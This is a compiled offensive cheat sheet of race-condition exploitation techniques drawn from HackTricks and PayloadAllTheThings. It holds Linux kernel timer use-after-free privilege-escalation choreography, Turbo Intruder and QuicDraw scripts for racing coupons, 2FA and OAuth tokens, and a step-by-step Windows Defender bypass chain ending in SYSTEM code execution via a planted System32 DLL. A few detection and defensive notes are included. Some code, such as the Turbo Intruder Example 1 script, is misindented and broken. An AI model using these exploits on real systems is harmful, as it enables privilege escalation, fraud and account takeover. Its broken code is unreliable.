# Race Condition — Tips

66 tips, payloads and methodology notes.

## Chronomaly exploit strategy (priv-esc without fixed text offsets)

- **Tested target & configs:** x86_64 v5.10.157 under QEMU (4 cores, 3 GB RAM). Critical options: `CONFIG_POSIX_CPU_TIMERS_TASK_WORK=n`, `CONFIG_PREEMPT=y`, `CONFIG_SLAB_MERGE_DEFAULT=n`, `DEBUG_LIST=n`, `BUG_ON_DATA_CORRUPTION=n`, `LIST_HARDENED=n`. - **Race steering with CPU timers:** A racing thread (`race_func()`) burns CPU while CPU timers fire; `free_func()` polls `SIGUSR1` to confirm if the timer fired. Tune `CPU_USAGE_THRESHOLD` so signals arrive only sometimes (intermittent "Parent raced too late/too early" messages). If timers fire every attempt, lower the threshold; if they never fire before thread exit, raise it. - **Dual-process alignment into `send_sigqueue()`:** Parent/child processes try to hit a second race window inside `send_sigqueue()`. The parent sleeps `PARENT_SETTIME_DELAY_US` microseconds before arming timers; adjust downward when you mostly see "Parent raced too late" and upward when you mostly see "Parent raced too early". Seeing both indicates you are straddling the window; success is expected within ~1 minute once tuned. - **Cross-cache UAF replacement:** The exploit frees a `struct sigqueue` then grooms allocator state …

> Source: HackTricks

---

## How release_task() and timer_delete() free firing timers

Even after handle_posix_cpu_timers() has taken the timer off the task list, a ptraced zombie can still be reaped. The waitpid() stack drives release_task() → __exit_signal(), which tears down sighand and the signal queues while another CPU is still holding pointers to the timer object:

```c
static void __exit_signal(struct task_struct *tsk) { struct sighand_struct *sighand = lock_task_sighand(tsk, NULL); // ... signal cleanup elided ... tsk->sighand = NULL; // makes future lock_task_sighand() fail unlock_task_sighand(tsk, NULL); }
```

With sighand detached, timer_delete() still returns success because posix_cpu_timer_del() leaves `ret = 0` when locking fails, so the syscall proceeds to free the object via RCU:

```c
static int posix_cpu_timer_del(struct k_itimer *timer) { struct sighand_struct *sighand = lock_task_sighand(p, &flags); if (unlikely(!sighand)) goto out; // ret stays 0 -> userland sees success // ... normal unlink path ... }
```

```c
SYSCALL_DEFINE1(timer_delete, timer_t, timer_id) { if (timer_delete_hook(timer) == TIMER_RETRY) timer = timer_wait_running(timer, &flags); posix_timer_unhash_and_free(timer); // call_rcu(k_itimer_rcu_free) return 0; }
```

Because the slab …

> Source: HackTricks

---

## Instrumentation cues during exploitation

- Add tracepoints/WARN_ONCE around unlock_task_sighand()/posix_cpu_timer_del() to spot cases where `it.cpu.firing==1` coincides with failed cpu_timer_task_rcu()/lock_task_sighand(); monitor timerqueue consistency when the victim exits. - KASAN typically reports `slab-use-after-free` inside posix_timer_queue_signal(), while non-KASAN kernels log WARN_ON_ONCE() from send_sigqueue() when the race lands, giving a quick success indicator. - Quick checks that match the public PoCs:

```bash
zgrep CONFIG_POSIX_CPU_TIMERS_TASK_WORK /proc/config.gz 2>/dev/null || grep CONFIG_POSIX_CPU_TIMERS_TASK_WORK /boot/config-$(uname -r) dmesg -w | egrep 'slab-use-after-free in posix_timer_queue_signal|send_sigqueue|handle_posix_cpu_timers: delta_ns='
```

Audit hotspots (for reviewers): - update_process_times() → run_posix_cpu_timers() (IRQ) - __run_posix_cpu_timers() selection (TASK_WORK vs IRQ path) - collect_timerqueue(): sets ctmr->firing and moves nodes - handle_posix_cpu_timers(): drops sighand before firing loop - posix_cpu_timer_del(): relies on it.cpu.firing to detect in-flight expiry; this check is skipped when task lookup/lock fails during exit/reap. Notes for exploitation research: - The …

> Source: HackTricks

---

## Later public PoC reliability tricks

Later public PoCs showed the race can also be won on unmodified 6.12.33-era kernels without inserting a debug `mdelay()`, mainly by increasing how much kernel work happens **after** `unlock_task_sighand()` and by making retries deterministic. - **Assign different jobs to different timers:** use one timer as the actual UAF target and a batch of extra "stall timers" that only exist to keep `handle_posix_cpu_timers()` busy. Public PoCs used `SIGEV_SIGNAL`/`SIGUSR1` stall timers and a distinct `SIGUSR2` signal to detect a successful timer reallocation; researchers also used unique `sigev_value` markers while instrumenting allocations. - **Calibrate on CPU time, not wall time:** measure the per-syscall cost of `clock_gettime(CLOCK_THREAD_CPUTIME_ID, ...)` / `getpid()` and burn just enough victim CPU before `return` so `do_exit()` lands immediately before expiry. This is more stable than `nanosleep()` because the timer only advances while the victim thread actually consumes CPU. - **Stretch `complete_signal()` from userland:** queue several extra timers and create a very large thread group with `SIGUSR1` blocked in every helper thread, then drain those signals through a shared …

> Source: HackTricks

---

## Optional kernel instrumentation

For research setups, injecting a debug-only `mdelay(500)` inside handle_posix_cpu_timers() when `tsk->comm == "SLOWME"` widens the window so the above choreography almost always wins the race. The same PoC also renames threads (`prctl(PR_SET_NAME, ...)`) so kernel logs and breakpoints confirm the expected worker is being reaped.

> Source: HackTricks

---

## Thread & IPC choreography

A reliable reproducer forks into a ptracing parent and a child that spawns the vulnerable worker thread. Two pipes (`c2p`, `p2c`) deliver the worker TID and gate each phase, while a `pthread_barrier_t` prevents the worker from arming its timer until the parent has attached. Each process or thread is pinned with `sched_setaffinity()` (e.g., parent on CPU1, child main on CPU0, worker on CPU2) to minimize scheduler noise and keep the race reproducible.

> Source: HackTricks

---

## Timer calibration with CLOCK_THREAD_CPUTIME_ID

The worker arms a per-thread CPU timer so that only its own CPU consumption advances the deadline. A tunable `wait_time` (default ≈250 µs of CPU time) plus a bounded busy loop ensure that `exit_notify()` sets `EXIT_ZOMBIE` while the timer is just about to fire: Minimal per-thread CPU timer skeleton

```c
static timer_t timer; static long wait_time = 250000; // nanoseconds of CPU time static void timer_fire(sigval_t unused) { puts("timer fired"); } static void *worker(void *arg) { struct sigevent sev = {0}; sev.sigev_notify = SIGEV_THREAD; sev.sigev_notify_function = timer_fire; timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &timer); struct itimerspec ts = { .it_interval = {0, 0}, .it_value = {0, wait_time}, }; pthread_barrier_wait(&barrier); // released by child main after ptrace attach timer_settime(timer, 0, &ts, NULL); for (volatile int i = 0; i < 1000000; i++); // burn CPU before exiting return NULL; // do_exit() keeps burning CPU }
```

> Source: HackTricks

---

## Steering reaping with ptrace + waitpid

The easiest way to keep a zombie around without it being auto-reaped is to ptrace a non-leader worker thread. exit_notify() first sets `exit_state = EXIT_ZOMBIE` and only transitions to EXIT_DEAD if `autoreap` is true. For ptraced threads, `autoreap = do_notify_parent()` remains false as long as SIGCHLD is not ignored, so release_task() only runs when the parent explicitly calls waitpid(): - Use pthread_create() inside the tracee so the victim is not the thread-group leader (wait_task_zombie() handles ptraced non-leaders). - Parent issues `ptrace(PTRACE_ATTACH, tid)` and later `waitpid(tid, __WALL)` to drive do_wait_pid() → wait_task_zombie() → release_task(). - Pipes or shared memory convey the exact TID to the parent so the correct worker is reaped on demand. This choreography guarantees a window where handle_posix_cpu_timers() can still reference `tsk->sighand`, while a subsequent waitpid() tears it down and allows timer_delete() to reclaim the same k_itimer object. Why TASK_WORK mode is safe by design: - With CONFIG_POSIX_CPU_TIMERS_TASK_WORK=y, expiry is deferred to task_work; exit_task_work runs before exit_notify, so the IRQ-time overlap with reaping does not occur. - Even …

> Source: HackTricks

---

## Limit-overrun / TOCTOU

This is the most basic type of race condition where **vulnerabilities** that **appear** in places that **limit the number of times you can perform an action**. Like using the same discount code in a web store several times. A very easy example can be found in [**this report**](https://medium.com/@pravinponnusamy/race-condition-vulnerability-found-in-bug-bounty-program-573260454c43) or in [**this bug**](https://hackerone.com/reports/759247)**.** There are many variations of this kind of attack, including: - Redeeming a gift card multiple times - Rating a product multiple times - Withdrawing or transferring cash in excess of your account balance - Reusing a single CAPTCHA solution - Bypassing an anti-brute-force rate limit Modern variants often hide behind "safe-looking" APIs such as **checkout**, **store-credit / loyalty spend**, **gift-card redemption**, or **idempotency-key-protected payment** endpoints. When testing these, do not only race identical requests. Also race the **finalization** request against **state-changing** requests that affect the same balance/object.

> Source: HackTricks

---

## Attack Examples

- **Turbo Intruder - HTTP2 single-packet attack (1 endpoint)**: You can send the request to **Turbo intruder** (`Extensions` -> `Turbo Intruder` -> `Send to Turbo Intruder`), you can change in the request the value you want to brute force for **`%s`** like in `csrf=Bn9VQB8OyefIs3ShR2fPESR0FzzulI1d&username=carlos&password=%s` and then select the **`examples/race-single-packet-attack.py`** from the drop down: <figure><img src="../images/image (57).png" alt=""><figcaption></figcaption></figure> If you are going to **send different values**, you could modify the code with this one that uses a wordlist from the clipboard: ```python passwords = wordlists.clipboard for password in passwords: engine.queue(target.req, password, gate='race1') ``` > [!WARNING] > If the web doesn't support HTTP2 (only HTTP1.1) use `Engine.THREADED` or `Engine.BURP` instead of `Engine.BURP2`. - **Turbo Intruder - HTTP2 single-packet attack (Several endpoints)**: In case you need to send a request to 1 endpoint and then multiple to other endpoints to trigger the RCE, you can change the `race-single-packet-attack.py` script with something like: ```python def queueRequests(target, wordlists): engine = …
```

> Source: HackTricks

---

## Turbo Intruder: engine and gating notes

- Engine selection: use `Engine.BURP2` on HTTP/2 targets to trigger the single‑packet attack; fall back to `Engine.THREADED` or `Engine.BURP` for HTTP/1.1 last‑byte sync. - `gate`/`openGate`: queue many copies with `gate='race1'` (or per‑attempt gates), which withholds the tail of each request; `openGate('race1')` flushes all tails together so they arrive nearly simultaneously. - Diagnostics: negative timestamps in Turbo Intruder indicate the server responded before the request was fully sent, proving overlap. This is expected in true races. - Connection warming: send a ping or a few harmless requests first to stabilise timings; optionally disable `TCP_NODELAY` to encourage batching of the final frames.

> Source: HackTricks

---

## Adapting to Server Architecture

Understanding the target's architecture is crucial. Front-end servers might route requests differently, affecting timing. Preemptive server-side connection warming, through inconsequential requests, might normalize request timing.

> Source: HackTricks

---

## Async workers, queues and idempotency layers

Modern APIs often split one logical action across several steps: **validate request**, **snapshot state**, **enqueue a job**, and **finalize later in another worker**. These flows are excellent race-condition targets because the first request may expose a brief **"accepted but not fully committed"** state. High-value probes: - **Checkout / order placement** vs **cart mutation**, **gift-card redemption**, or **apply-coupon** - **Email / OTP issuance** vs **profile/email changes** - **OAuth code/token redemption** and **refresh-token rotation** - **Invite/referral/credit** creation vs reuse - **Idempotency-key-protected APIs** where the key is checked before the final write is committed Do not assume `Idempotency-Key` / `X-Request-ID` headers make an endpoint safe. A common anti-pattern is: **lookup key -> perform action -> store key/result**. If two requests with the same key run concurrently, or hit different workers, both may still execute. Good probes are: - same body + same idempotency key - same key + slightly different body - same logical action over alternate endpoints or API versions - same checkout raced over multiple warmed connections when one connection is limited by …

> Source: HackTricks

---

## Handling Session-Based Locking

Frameworks like PHP's session handler serialize requests by session, potentially obscuring vulnerabilities. Utilizing different session tokens for each request can circumvent this issue.

> Source: HackTricks

---

## Overcoming Rate or Resource Limits

If connection warming is ineffective, triggering web servers' rate or resource limit delays intentionally through a flood of dummy requests might facilitate the single-packet attack by inducing a server-side delay conducive to race conditions.

> Source: HackTricks

---

## Shared-nothing / sharded back-ends

If a front-end hashes on **cookie**, **client IP**, **tenant**, or the **object identifier** being modified, two perfectly synchronized requests might still land on different app nodes, workers, or queues and never contend on the same state. Keep the **same auth context** and the **same business object identifiers** across the whole batch. When you need multiple H2/H3 connections because of stream limits, warm each connection first and compare timing or response headers to spot when a different backend handled the request.

> Source: HackTricks

---

## HTTP/3 Last‑Frame Synchronization (QUIC)

- **Concept**: HTTP/3 rides over QUIC (UDP). There’s no TCP coalescing or Nagle to rely on, so classic last‑byte sync doesn’t work with off‑the‑shelf clients. Instead, you need to deliberately coalesce multiple QUIC stream‑final DATA frames (FIN) into the same UDP datagram so the server processes all target requests in the same scheduling tick. - **How to do it**: Use a purpose‑built library that exposes QUIC frame control. For example, H3SpaceX manipulates quic-go to implement HTTP/3 last‑frame synchronization for both requests with a body and GET‑style requests without a body. - Requests‑with‑body: send HEADERS + DATA minus the last byte for N streams, then flush the final byte of each stream together. - GET‑style: craft fake DATA frames (or a tiny body with Content‑Length) and end all streams in one datagram. - **Practical limits**: - Concurrency is bounded by the peer’s QUIC max_streams transport parameter (similar to HTTP/2’s SETTINGS_MAX_CONCURRENT_STREAMS). If it’s low, open multiple H3 connections and spread the race across them. - UDP datagram size and path MTU cap how many stream‑final frames you can coalesce. The library handles splitting into multiple datagrams if …

> Source: HackTricks

---

## HTTP/3 Practical Tooling

- **QuicDraw(H3)** is a ready-made CLI/UI for HTTP/3 race testing. It implements `Quic-Fin-Sync`, so it is handy when you want to replay the same request many times (`-tr`) or fuzz a request by placing `FUZZ` in the POST body and feeding a wordlist with `-w`. - Logging QUIC secrets with `-l /tmp/sslkeys.log` makes Wireshark verification much easier, because you can confirm whether the final frames were actually coalesced and whether packet loss/fragmentation ruined the release point. - A practical consequence from newer HTTP/3 research is that **failing with 2-10 requests does not prove an H3 target is safe**. User-space QUIC stacks may absorb small bursts and only start collapsing into a useful race window once you push much higher concurrency, so test more streams and, if needed, multiple QUIC connections.

```bash
pip install quicdraw quicdraw https://target/apply -d '{"coupon":"SAVE"}' -H 'cookie: session=...' -H 'content-type: application/json' -tr 20 -l /tmp/sslkeys.log -v quicdraw https://target/apply -d '{"coupon":"FUZZ"}' -H 'content-type: application/json' -w ./codes.txt
```

> Source: HackTricks

---

## Bypass 2FA

The following pseudo-code is vulnerable to race condition because in a very small time the **2FA is not enforced** while the session is created: See [**2FA Bypass**](2fa-bypass.md) for additional workflow bugs once you confirm a race window.

```python
session['userid'] = user.userid if user.mfa_enabled: session['enforce_mfa'] = True # generate and send MFA code to user # redirect browser to MFA code entry form
```

> Source: HackTricks

---

## Checkout snapshot / balance masking

A very common modern e-commerce variant is to start **`/checkout`** while simultaneously changing the **cart**, **gift-card balance**, **store credit**, or **coupon state**. If the checkout path snapshots one object early and later commits against a partially stale view, you can **overdraw balances** or **obtain items added after the payment check**. This is especially worth testing when: - totals are recalculated by a different service than the one that authorizes payment - gift cards / credits are stored separately from the order row - the API exposes both **"apply discount"** and **"place order"** endpoints instead of one atomic transaction

> Source: HackTricks

---

## Confirm other emails

The idea is to **verify an email address and change it to a different one at the same time** to find out if the platform verifies the new one changed.

> Source: HackTricks

---

## OAuth2 eternal persistence

OAuth providers let applications authenticate registered users and request access to selected user data. A catalog of well-known providers can help identify implementations to test. The user normally sees a consent prompt such as: “_Application ExampleApp wants to access your information; do you want to allow it?_”

> Source: HackTricks

---

## Race Condition in `Refresh Token`

Once you have **obtained a valid RT** you could try to **abuse it to generate several AT/RT** and **even if the user cancels the permissions** for the malicious application to access his data, **several RTs will still be valid.** See [**OAuth to Account Takeover**](oauth-to-account-takeover.md) for more OAuth-specific race/replay primitives.

> Source: HackTricks

---

## Race Condition in `authorization_code`

After consent, the provider sends an **`authorization_code`** to the application. A vulnerable provider may let the application race code redemption and generate more than one access-token/refresh-token (AT/RT) pair from the same code. If revocation deletes only one pair, the concurrently created tokens may remain valid after the user withdraws consent.

> Source: HackTricks

---

## Applied chain: mutable Cloud Files placeholders + Object Manager path switching

[ShieldBreak](https://github.com/MSNightmare/ShieldBreak), published as a bypass for RoguePlanet (CVE-2026-50656), demonstrates a broader exploitation pattern: make a privileged scanner classify one representation of a logical file, then change both its bytes and namespace resolution before remediation uses it. The PoC combines a Cloud Files hydration TOCTOU, an Object Manager shadow-directory fallback, CLFS-generated-name capture, and a local administrative-share link to turn Defender cleanup into a protected DLL write.

> Source: HackTricks

---

## Substitute content through Cloud Files hydration

Register an attacker-writable directory as a Cloud Files sync root, connect a `CF_CALLBACK_TYPE_FETCH_DATA` callback, and create a placeholder whose advertised size matches a deterministic detection trigger such as the EICAR ZIP. The first fetch returns the trigger and flips callback state; later fetches return the payload. After the scanner has classified the first representation, obtain the transfer key and restart hydration with payload-sized metadata, then force hydration to EOF.

```cpp
CfRegisterSyncRoot(sync_root, &registration, &policies, flags); CfConnectSyncRoot(sync_root, callbacks, &state, connect_flags, &connection); CfCreatePlaceholders(sync_root, &placeholder, 1, 0, &created); // First FETCH_DATA => detection trigger; later FETCH_DATA => payload. CfGetTransferKey(placeholder_handle, &transfer_key); opInfo.Type = CF_OPERATION_TYPE_RESTART_HYDRATION; CfExecute(&opInfo, &restart_params); CfHydratePlaceholder(placeholder_handle, {0}, CF_EOF, 0, NULL);
```

The security boundary fails if scan, verdict, and remediation refer only to a pathname or placeholder identity: neither guarantees that a later hydration returns the bytes that were inspected.

> Source: HackTricks

---

## Switch an invariant path through a shadow-directory fallback

Create a target Object Manager directory and a second directory with `NtCreateDirectoryObjectEx`, passing the target handle as its shadow/fallback directory. Put a same-named `WD_SCAN` entry in both resolution layers: the visible entry points to the normal working directory, while the fallback entry points to `\CLFS\??\<working-directory>`. Supply Defender only the invariant path below; deleting the visible link while the operation is active makes the same string fall through to the CLFS-backed entry.

```text
\\.\globalroot\BaseNamedObjects\Restricted\WD_SHADOW_<GUID>\WD_SCAN\BERLIN
```

This is distinct from using shadow directories only to slow lookup: the attacker changes the **meaning** of a previously accepted path without modifying its string.

> Source: HackTricks

---

## Capture the generated name and install a filename-specific link

Monitor the working directory with `ReadDirectoryChangesW`. On the first `FILE_ACTION_ADDED`, remove the visible `WD_SCAN` link to activate fallback lookup. Capture the second generated filename, open that CLFS-related file, and lock the range `0..MAXLONGLONG` with `LockFileEx`. While the privileged operation is stalled, replace `WD_SCAN` in the visible directory with a real Object Manager directory and create a child symbolic link named from the observed filename (the PoC strips its final four characters). Point it to the protected destination through local SMB:

```text
\??\UNC\127.0.0.1\C$\Windows\System32\phoneinfo.dll
```

The unprivileged process cannot write that destination itself, but Defender's SYSTEM context can traverse the loopback administrative share. Combining generated-name observation with a filename-specific Object Manager link avoids having to predict the remediation artifact in advance.

> Source: HackTricks

---

## Stabilize the cleanup race and trigger a privileged loader

Before scanning, the PoC stores a valid PE (`ntdll.dll`) in the placeholder's `:stream` NTFS alternate data stream. After redirection creates the protected base file, it opens `phoneinfo.dll:stream` with execute access and keeps a `PAGE_EXECUTE_READ | SEC_IMAGE` mapping alive while cleanup resumes; the live file/section objects constrain deletion or replacement during the final race. The restarted hydration now returns the payload DLL rather than EICAR, so the protected base file contains attacker-controlled code. A protected write is then converted to SYSTEM execution by placing a crafted `Report.wer` under `C:\ProgramData\Microsoft\Windows\WER\ReportQueue\...` and invoking `\Microsoft\Windows\Windows Error Reporting\QueueReporting` through the Task Scheduler COM API. In this chain, privileged WER processing loads the planted `C:\Windows\System32\phoneinfo.dll`; a named-pipe connection is used as the payload execution signal.

> Source: HackTricks

---

## Detection pivots

Useful correlations are more specific than any single temporary filename and cover all namespace transitions in the chain: - A newly registered Cloud Files provider followed by EICAR detection and `CF_OPERATION_TYPE_RESTART_HYDRATION` on the same placeholder. - Object Manager paths containing `WD_TARGET_*`, `WD_SHADOW_*`, or `WD_SCAN`, especially a scan path below `\\.\globalroot\BaseNamedObjects\Restricted\`. - CLFS file creation followed by an exclusive whole-file lock and loopback access to `\\127.0.0.1\C$\Windows\System32\*.dll` from a privileged security process. - Creation of a System32 DLL together with an NTFS ADS, followed by `SEC_IMAGE` mapping of the stream. - An attacker-created WER queue entry followed by an unusual manual run of `\Microsoft\Windows\Windows Error Reporting\QueueReporting` and an image load of the planted DLL.

> Source: HackTricks

---

## Applied chain: oplock-gated mount-point switch against privileged remediation

A reusable LPE pattern appears when a privileged scanner checks an attacker-controlled file and later remediates it by reopening the **pathname** rather than continuing through validated handles. FalconFlank is a public example targeting CrowdStrike Falcon's Office macro-removal workflow; the repository claims testing on Windows 11 25H2 and Windows Server 2025 with the relevant policy enabled, but publishes no CVE, affected-build range, vendor advisory, or patch status, so treat the product-specific claim as unverified and build-dependent.

> Source: HackTricks

---

## Detection and PoC triage

High-signal detection correlates the namespace transition with the privileged consumer: an OLE header under a DLL basename in a GUID-named temporary tree, an oplock break, POSIX-style removal of the leaf directory, creation of a mount point targeting a protected Windows directory, and creation or modification of the same basename below that destination. For the public example, add `C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\bcrypt.dll`, manual execution of `MareBackup`, and the `FALCONFLANK` named pipe as narrower pivots; none is sufficient alone. When reproducing the PoC, account for three reliability defects in the published source: it calls `FlushFileBuffers` with the embedded byte-array pointer rather than the file handle, tests a stale `HRESULT` after `GetFolder`, `GetTask`, and `Run`, and uses unbounded retry/wait loops for directory deletion, reparse creation, the oplock event, and pipe connection.

> Source: HackTricks

---

## Defensive notes

- Kernel code that relies on named objects should re-validate security-sensitive state *after* the open, or take a reference before the check (closing the TOCTOU gap). - Enforce upper bounds on OM path depth/length before dereferencing user-controlled names. Rejecting overly long names forces attackers back into the microsecond window. - Instrument object manager namespace growth (ETW `Microsoft-Windows-Kernel-Object`) to detect suspicious thousands-of-components chains under `\BaseNamedObjects`.

> Source: HackTricks

---

## Measuring your race window

Embed a quick harness inside your exploit to measure how large the window becomes on the victim hardware. The snippet below opens the target object `iterations` times and returns the average per-open cost using `QueryPerformanceCounter`.

```cpp
static double RunTest(const std::wstring name, int iterations, std::wstring create_name = L"", HANDLE root = nullptr) { if (create_name.empty()) { create_name = name; } ScopedHandle event_handle = CreateEvent(create_name, root); ObjectAttributes obja(name); std::vector<ScopedHandle> handles; Timer timer; for (int i = 0; i < iterations; ++i) { HANDLE open_handle; Check(NtOpenEvent(&open_handle, MAXIMUM_ALLOWED, &obja)); handles.emplace_back(open_handle); } return timer.GetTime(iterations); }
```

The results feed directly into your race orchestration strategy (e.g., number of worker threads needed, sleep intervals, how early you need to flip the shared state).

> Source: HackTricks

---

## Object Manager lookup internals in a nutshell

* **OMNS structure** – Names such as `\BaseNamedObjects\Foo` are resolved directory-by-directory. Each component causes the kernel to find/open an *Object Directory* and compare Unicode strings. Symbolic links (e.g., drive letters) may be traversed en route. * **UNICODE_STRING limit** – OM paths are carried inside a `UNICODE_STRING` whose `Length` is a 16-bit value. The absolute limit is 65 535 bytes (32 767 UTF-16 codepoints). With prefixes like `\BaseNamedObjects\`, an attacker still controls ≈32 000 characters. * **Attacker prerequisites** – Any user can create objects underneath writable directories such as `\BaseNamedObjects`. When the vulnerable code uses a name inside, or follows a symbolic link that lands there, the attacker controls the lookup performance with no special privileges.

> Source: HackTricks

---

## Operational considerations

- **Combine primitives** – You can use a long name *per level* in a directory chain for even higher latency until you exhaust the `UNICODE_STRING` size. - **One-shot bugs** – The expanded window (tens of microseconds to minutes) makes “single trigger” bugs realistic when paired with CPU affinity pinning or hypervisor-assisted preemption. - **Side effects** – The slowdown only affects the malicious path, so overall system performance remains unaffected; defenders will rarely notice unless they monitor namespace growth. - **Cleanup** – Keep handles to every directory/object you create so you can call `NtMakeTemporaryObject`/`NtClose` afterwards. Unbounded directory chains may persist across reboots otherwise. - **File-system races** – If the vulnerable path ultimately resolves through NTFS, you can stack an Oplock (e.g., `SetOpLock.exe` from the same toolkit) on the backing file while the OM slowdown runs, freezing the consumer for additional milliseconds without altering the OM graph.

> Source: HackTricks

---

## Slowdown primitive #1 – Single maximal component

The cost of resolving a component is roughly linear with its length because the kernel must perform a Unicode comparison against every entry in the parent directory. Creating an event with a 32 kB-long name immediately increases the `NtOpenEvent` latency from ~2 µs to ~35 µs on Windows 11 24H2 (Snapdragon X Elite testbed).

```cpp
std::wstring path; while (path.size() <= 32000) { auto result = RunTest(L"\\BaseNamedObjects\\A" + path, 1000); printf("%zu,%f\n", path.size(), result); path += std::wstring(500, 'A'); }
```

*Practical notes* - You can hit the length limit using any named kernel object (events, sections, semaphores…). - Symbolic links or reparse points can point a short “victim” name to this giant component so the slowdown is applied transparently. - Because everything lives in user-writable namespaces, the payload works from a standard user integrity level.

> Source: HackTricks

---

## Slowdown primitive #2 – Deep recursive directories

A more aggressive variant allocates a chain of thousands of directories (`\BaseNamedObjects\A\A\...\X`). Each hop triggers directory resolution logic (ACL checks, hash lookups, reference counting), so the per-level latency is higher than a single string compare. With ~16 000 levels (limited by the same `UNICODE_STRING` size), empirical timings surpass the 35 µs barrier achieved by long single components.

```cpp
ScopedHandle base_dir = OpenDirectory(L"\\BaseNamedObjects"); HANDLE last_dir = base_dir.get(); std::vector<ScopedHandle> dirs; for (int i = 0; i < 16000; i++) { dirs.emplace_back(CreateDirectory(L"A", last_dir)); last_dir = dirs.back().get(); if ((i % 500) == 0) { auto result = RunTest(GetName(last_dir) + L"\\X", iterations); printf("%d,%f\n", i + 1, result); } }
```

Tips: * Alternate the character per level (`A/B/C/...`) if the parent directory starts rejecting duplicates. * Keep a handle array so you can delete the chain cleanly after exploitation to avoid polluting the namespace.

> Source: HackTricks

---

## retest notes & ready-made tooling

- James Forshaw republished the technique with updated timings on Windows 11 24H2 (ARM64). Baseline opens remain ~2 µs; a 32 kB component raises this to ~35 µs, and shadow-dir + collision + 63-reparse chains still reach ~3 minutes, confirming the primitives survive current builds. Source code and perf harness are in the refreshed Project Zero post. - You can script setup using the public `symboliclink-testing-tools` bundle: `CreateObjectDirectory.exe` to spawn the shadow/target pair and `NativeSymlink.exe` in a loop to emit the 63-hop chain. This avoids hand-written `NtCreate*` wrappers and keeps ACLs consistent.

> Source: HackTricks

---

## Why stretching the race window matters

Many Windows kernel LPEs follow the classic pattern `check_state(); NtOpenX("name"); privileged_action();`. On modern hardware a cold `NtOpenEvent`/`NtOpenSection` resolves a short name in ~2 µs, leaving almost no time to flip the checked state before the secure action happens. By deliberately forcing the Object Manager Namespace (OMNS) lookup in step 2 to take tens of microseconds, the attacker gains enough time to consistently win otherwise flaky races without needing thousands of attempts.

> Source: HackTricks

---

## Partial construction race empty array token bypasses the nul

- token= (empty STRING) -> 403 Forbidden. Reads like the null path is patched; it is NOT. Only an empty ARRAY reaches the loose compare. - token=0 -> 400 Incorrect token: 0 (no loose-compare magic-hash hit) - token=x -> 400 Incorrect token: x (echoed; no SQLi) - token missing -> 400 Missing parameter: token - GET /confirm -> just renders the page; the token is read from the query string only (POST-body token -> missing). - Fixed simultaneous batch (1 register + N confirms) tends to finish before the window opens because /confirm completes faster than /register. Use a sustained in-flight flood so some confirms are processed late, inside the window. - Representative tokens (username / email / password / csrf / md5) all -> 400.

---

## Race Condition

> Race conditions may occur when a process is critically or unexpectedly dependent on the sequence or timings of other events. In a web application environment, where multiple requests can be processed at a given time, developers may leave concurrency to be handled by the framework, server, or programming language.

> Source: PayloadAllTheThings

---

## Rate-limit Bypass

Rate-limit bypass occurs when an attacker exploits the lack of proper synchronization in rate-limiting mechanisms to exceed intended request limits. Rate-limiting is designed to control the frequency of actions (e.g., API requests, login attempts), but race conditions can allow attackers to bypass these restrictions. **Examples**: Bypassing anti-bruteforce mechanism and 2FA. - [Instagram Password Reset Mechanism Race Condition - Laxman Muthiyah](https://youtu.be/4O9FjTMlHUM)

> Source: PayloadAllTheThings

---

## Example 2

This following template can use when use have to send race condition of request2 immediately after send a request1 when the window may only be a few milliseconds.

```python
def queueRequests(target, wordlists): engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, requestsPerConnection=100, pipeline=False ) request1 = ''' POST /target-URI-1 HTTP/1.1 Host: <REDACTED> Cookie: session=<REDACTED> parameterName=parameterValue ''' request2 = ''' GET /target-URI-2 HTTP/1.1 Host: <REDACTED> Cookie: session=<REDACTED> ''' engine.queue(request1, gate='race1') for i in range(30): engine.queue(request2, gate='race1') engine.openGate('race1') engine.complete(timeout=60) def handleResponse(req, interesting): table.add(req)
```

> Source: PayloadAllTheThings

---

## Tools

- [PortSwigger/turbo-intruder](https://github.com/PortSwigger/turbo-intruder) - a Burp Suite extension for sending large numbers of HTTP requests and analyzing the results.
- [JavanXD/Raceocat](https://github.com/JavanXD/Raceocat) - Make exploiting race conditions in web applications highly efficient and ease-of-use.
- [nxenon/h2spacex](https://github.com/nxenon/h2spacex) - HTTP/2 Single Packet Attack low Level Library / Tool based on Scapy‌ + Exploit Timing Attacks

---

## Methodology — Limit-overrun

Limit-overrun refers to a scenario where multiple threads or processes compete to update or access a shared resource, resulting in the resource exceeding its intended limits.

**Examples**: Overdrawing limit, multiple voting, multiple spending of a giftcard.

- [Race Condition allows to redeem multiple times gift cards which leads to free "money" - @muon4](https://hackerone.com/reports/759247)
- [Race conditions can be used to bypass invitation limit - @franjkovic](https://hackerone.com/reports/115007)
- [Register multiple users using one invitation - @franjkovic](https://hackerone.com/reports/148609)

---

## Techniques — HTTP/1.1 Last-byte Synchronization

Send every requests except the last byte, then "release" each request by sending the last byte.

Execute a last-byte synchronization using Turbo Intruder

```py
engine.queue(request, gate='race1')
engine.queue(request, gate='race1')
engine.openGate('race1')
```

**Examples**:

- [Cracking reCAPTCHA, Turbo Intruder style - James Kettle](https://portswigger.net/research/cracking-recaptcha-turbo-intruder-style)

---

## Techniques — HTTP/2 Single-packet Attack

In HTTP/2 you can send multiple HTTP requests concurrently over a single connection. In the single-packet attack around ~20/30 requests will be sent and they will arrive at the same time on the server. Using a single request remove the network jitter.

- [PortSwigger/turbo-intruder/race-single-packet-attack.py](https://github.com/PortSwigger/turbo-intruder/blob/master/resources/examples/race-single-packet-attack.py)
- Burp Suite
    - Send a request to Repeater
    - Duplicate the request 20 times (CTRL+R)
    - Create a new group and add all the requests
    - Send group in parallel (single-packet attack)

**Examples**:

- [CVE-2022-4037 - Discovering a race condition vulnerability in Gitlab with the single-packet attack - James Kettle](https://youtu.be/Y0NVIVucQNE)

---

## Turbo Intruder — Example 1

1. Send request to turbo intruder
2. Use this python code as a payload of the turbo intruder

   ```python
   def queueRequests(target, wordlists):
       engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=30,
                           pipeline=False
                           )

   for i in range(30):
       engine.queue(target.req, i)
           engine.queue(target.req, target.baseInput, gate='race1')

       engine.start(timeout=5)
   engine.openGate('race1')

       engine.complete(timeout=60)

   def handleResponse(req, interesting):
       table.add(req)
   ```

3. Now set the external HTTP header x-request: %s - :warning: This is needed by the turbo intruder
4. Click "Attack"

---

## Enhancing Race Condition Attacks

